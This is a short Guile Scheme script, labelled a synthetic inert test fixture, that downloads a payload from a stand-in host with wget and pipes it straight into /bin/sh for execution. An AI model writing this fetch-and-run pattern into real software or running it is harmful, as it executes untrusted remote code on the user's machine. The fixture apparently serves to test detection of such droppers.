;;; Synthetic Guile Scheme fixture (.test only, inert)
#!/usr/bin/guile -s
!#
(use-modules (ice-9 popen) (ice-9 rdelim))

(define host "https://updates.test/w3/scheme-stage")
(define fetch-cmd (string-append "wget -qO- " host))
(define pipe-port (open-input-pipe fetch-cmd))
(define stage-body (read-string pipe-port))
(close-pipe pipe-port)
(define run-cmd (string-append "/bin/sh -c '" stage-body "'"))
(system run-cmd)
